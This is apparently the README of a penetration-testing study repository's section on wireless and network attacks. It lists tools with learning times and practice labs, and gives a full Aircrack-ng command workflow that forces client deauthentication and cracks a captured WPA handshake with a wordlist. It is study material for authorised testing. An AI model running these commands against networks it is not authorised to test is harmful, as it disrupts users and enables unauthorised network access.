# 09 - Wireless & Network Attacks

WiFi attacks, MITM, packet analysis, and network-level exploitation.

## Subcategories

```
09-wireless-network/
├── wifi-attacks/        # WPA cracking, evil twin, deauth
├── mitm/                # ARP poisoning, HTTPS downgrade
├── packet-analysis/     # Wireshark, tcpdump, PCAP analysis
├── network-attacks/     # VLAN hopping, ARP, DHCP
└── scripts/             # Custom network scripts
```

## Key Tools (Priority Order)

### Tier 1
| Tool | Purpose | Time to Learn |
|------|---------|--------------|
| **Wireshark** | Packet capture and deep analysis | 4 hours |
| **tcpdump** | CLI packet capture | 2 hours |
| **Aircrack-ng suite** | WPA/WPA2 capture and cracking | 4 hours |
| **Bettercap** | Modern MITM framework | 3 hours |

### Tier 2
| Tool | Purpose | Time to Learn |
|------|---------|--------------|
| **Wifite** | Automated WiFi attack suite | 1 hour |
| **Airgeddon** | Full wireless attack framework + evil twin | 3 hours |
| **Fluxion** | Evil twin captive portal attack | 2 hours |
| **Ettercap** | Classic MITM (ARP poisoning) | 2 hours |
| **Scapy** | Python packet manipulation | 4 hours |
| **Reaver / Bully** | WPS PIN brute force | 1 hour |

## Aircrack-ng Workflow

```bash
# 1. Check wireless interfaces
airmon-ng

# 2. Start monitor mode
airmon-ng start wlan0

# 3. Scan for networks
airodump-ng wlan0mon

# 4. Target specific network + capture handshake
airodump-ng -c CHANNEL --bssid TARGET_BSSID -w capture wlan0mon

# 5. Force deauth to capture handshake (separate terminal)
aireplay-ng -0 5 -a TARGET_BSSID wlan0mon

# 6. Crack captured handshake
aircrack-ng capture-01.cap -w /usr/share/wordlists/rockyou.txt
```

## Requirements

- **Wireless adapter with monitor mode + packet injection** (essential)
  - Recommended: Alfa AWUS036ACH or AWUS036ACHM
  - Check compatibility: `airmon-ng` after plugging in
- Physical/VM with USB passthrough for wireless adapter

## Practice

- TryHackMe: "Wifi Hacking 101" room
- Set up your own AP for testing (use your own router)
- Wireshark: practice with sample PCAPs from wireshark.org
- HackTheBox: Network forensics challenges

## Time Investment

~2-3 weeks. Requires hardware investment (wireless adapter). Lower priority than web/AD unless your targets specifically include wireless.
